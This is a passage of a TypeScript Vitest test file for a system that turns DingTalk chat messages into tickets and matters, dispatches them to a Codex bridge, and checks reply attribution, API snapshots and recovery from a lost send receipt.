  vi.spyOn(ReviewAgent.prototype,'evaluateMessages').mockImplementation(async (_model,input)=>{
    const {inputs}=input as {inputs:{id:string;text:string}[]}
    return {fragments:inputs.map(row=>({input:row.id,start:0,end:row.text.length,outcome:'existing',target:ticket.matterId!,
      progress:row.text,reason:'对应已绑定的问题',references:[]}))}
  })
  const at = Date.parse(ticket.assignments.at(-1)!.report!.at)+1000
  const parent=dingTalkMessage('op1',{text:fixture.signals[3].text,at:new Date(at).toISOString(),addressed:undefined,senderId:'me'})
  runtime.receiveDingTalk(parent)
  const parentId=key('dingtalk',parent.conversationId,parent.messageId)
  runtime.store.set(attribution(parentId),{workId:ticket.id,ticketId:ticket.id,kind:'ticket',via:'judgment',at:parent.at})
  const follow=runtime['followConsumer']!
  follow.refresh()
  const reply=fixture.signals.find((s:{messageId:string})=>s.messageId==='reply')
  const message=dingTalkMessage(reply.messageId,{text:reply.text,senderId:reply.senderId,replyToMessageId:parent.messageId,at:new Date(at+1000).toISOString()})
  const journal=new CollectionStore(runtime.store)
  const account=key('test:direct','*')
  const record={id:key(message.conversationId,message.messageId),group:message.conversationId,kind:'message',at:at+1000,
    text:message.text,detail:{message:message.messageId,sender:message.senderId,quote:parent.messageId,mention:true}}
  time.mockReturnValue(at+1000)
  journal.put('dingtalk',account,record)
  runtime['receiveCollectedDingTalk'](message)
  time.mockReturnValue(at+1218)
  journal.put('dingtalk',account,{...record,detail:{...record.detail,direct:false}})
  runtime['receiveCollectedDingTalk']({...message,addressed:undefined})
  await assessment.tick()
  time.mockReturnValue(at+18000)
  await assessment.tick()
  await runtime.idle()
  expect(review).toHaveBeenCalledTimes(3)
  const triggerId=key('dingtalk',message.conversationId,message.messageId)
  expect(runtime.store.decisions.get(runtime.store.triggers.disposition(triggerId)!.decisionId!)?.kind).toBe('ignore')
  expect(runtime.store.get(attribution(triggerId))).toMatchObject({via:'quote',workId:ticket.id})
  follow.refresh()
  await vi.waitFor(()=>expect(runtime.store.db.prepare("SELECT state,reason FROM follow_consumption WHERE trigger_id=?").get(triggerId)).toMatchObject({state:'pending'}))
  time.mockReturnValue(at+180000)
  await runtime.idle()
  const current=runtime.store.tickets.get(ticket.id)!
  expect(runtime.store.db.prepare(`SELECT b.work_id AS owner, t.target FROM follow_binding b
    JOIN follow_consumption f USING(scope_key) JOIN follow_target t USING(scope_key,message_id)
    JOIN follow_confirmation c USING(scope_key,message_id,revision,generation) WHERE f.trigger_id=?`).all(triggerId))
    .toEqual([{owner:ticket.matterId,target:ticket.id}])
  expect(current.inputs.filter(input=>input.kind==='trigger' && input.triggerId===triggerId)).toMatchObject([{context:true}])
  expect(current.undelivered).toEqual([])
  const prompts=readFileSync(join(directory,'codex-direct-calls.jsonl'),'utf8').trim().split('\n').map(line=>JSON.parse(line).prompt)
  if(login){
    expect(runtime.store.triggers.get(triggerId)?.text).toBe(reply.text)
    expect(prompts.filter(prompt=>prompt.includes(login))).toHaveLength(1)
    expect(prompts.join('\n')).not.toContain('请继续核实版本')
    const payload=JSON.parse(prompts.at(-1)!.split('\n\n').find((part:string)=>part.startsWith('{"request"'))!)
    expect(payload.inputs).toMatchObject([{context:true,evidence:{id:triggerId,text:login}}])
  } else expect(prompts.filter(prompt=>prompt.includes(reply.text))).toHaveLength(1)
  expect(prompts.at(-1)).toContain('"context":true')
  expect(prompts.at(-1)).not.toContain('"requesterFollowup":true')
})

it('keeps two separately authorized deliveries on one matter across the panel and Mate',async()=>{
  const workspace=await startDirect({},'已核对，等待验收。')
  const first=await acceptDirect(workspace,dingTalkMessage('inspect',{text:'排查混剪上传卡住'}),'排查混剪上传')
  await runtime.idle()
  const owner=runtime.store.tickets.get(first)!.matterId!
  expect(runtime.store.db.prepare('SELECT ticket,turn FROM matter_dispatch WHERE matter=?').all(owner))
    .toMatchObject([{ticket:first,turn:'turn-0'}])
  const message=dingTalkMessage('verify',{text:'请单独核对混剪上传的兼容性'})
  expect(runtime.receiveDingTalk(message)).toBe('stored')
  await runtime.idle()
  const trigger_id=key('dingtalk',message.conversationId,message.messageId)
  await route({kind:'accept',trigger_id,codex_workspace:workspace,title:'核对兼容性',matter_id:owner,
    reviewed_ticket_ids:[first],reason:'独立验证兼容性',acknowledgement:'我来核对兼容性。'})
  await runtime.idle()
  const children=runtime.store.tickets.list().filter(t=>t.matterId===owner)
  expect(children).toHaveLength(2)
  const list=await api('GET','works')
  expect(list.body).toMatchObject({version:1,items:[{kind:'matter',id:owner,ticketCount:2}]})
  const detail=await api('GET','works/'+owner)
  expect(detail.status).toBe(200)
  expect(detail.body).toMatchObject({aggregate:{id:owner,tickets:expect.arrayContaining(children.map(t=>expect.objectContaining({id:t.id})))}})
  const mate=await api('GET','mate/snapshot')
  expect(mate.body).toMatchObject({version:1,tickets:[{matterId:owner}],linkedTickets:[{matterId:owner},{matterId:owner}]})
})

it('reconciles an accepted Codex input after a lost send receipt without a second send', async()=>{
  const workspace=await startDirect({},'已核对，等待验收。',true)
  const id=await acceptDirect(workspace)
  await runtime.idle()
  const before=runtime.store.tickets.get(id)!
  const db=runtime.store.db
  const binding=JSON.parse(String(db.prepare('SELECT value FROM codex_ticket_binding WHERE ticket=?').get(id)?.value))
  const queued=runtime.engine.note(id,'补充一个测试样本')
  await runtime.idle()
  const calls=join(directory,'codex-direct-calls.jsonl')
  const sent=readFileSync(calls,'utf8').trim().split('\n')
  expect(sent).toHaveLength(2)
  const prompt=JSON.parse(sent[1]!).prompt
  const operation=prompt.match(/Dispatch ([a-f0-9-]+)\./)[1]
  // Restore the local state at the durable pre-send boundary, keeping the bridge's received turn.
  runtime.store.atomic(()=>{
    runtime.store.tickets.save(queued)
    db.prepare('UPDATE codex_ticket_binding SET value=? WHERE ticket=?').run(JSON.stringify({...binding,state:'running',
      current:{id:operation,assignment:before.assignments.at(-1)!.id,prompt,inputs:queued.undelivered,creating:false}}),id)
    db.prepare("UPDATE matter_dispatch SET state='unknown',turn=NULL WHERE id=?").run(operation)
  })
  await restart(runtime.machine)
  await runtime.ready
  await runtime.idle()
  expect(readFileSync(calls,'utf8').trim().split('\n')).toHaveLength(2)
  expect(runtime.store.tickets.get(id)?.undelivered).toEqual([])
  expect(runtime.store.db.prepare('SELECT turn,state FROM matter_dispatch WHERE id=?').get(operation)).toMatchObject({turn:'turn-1',state:'completed'})
})
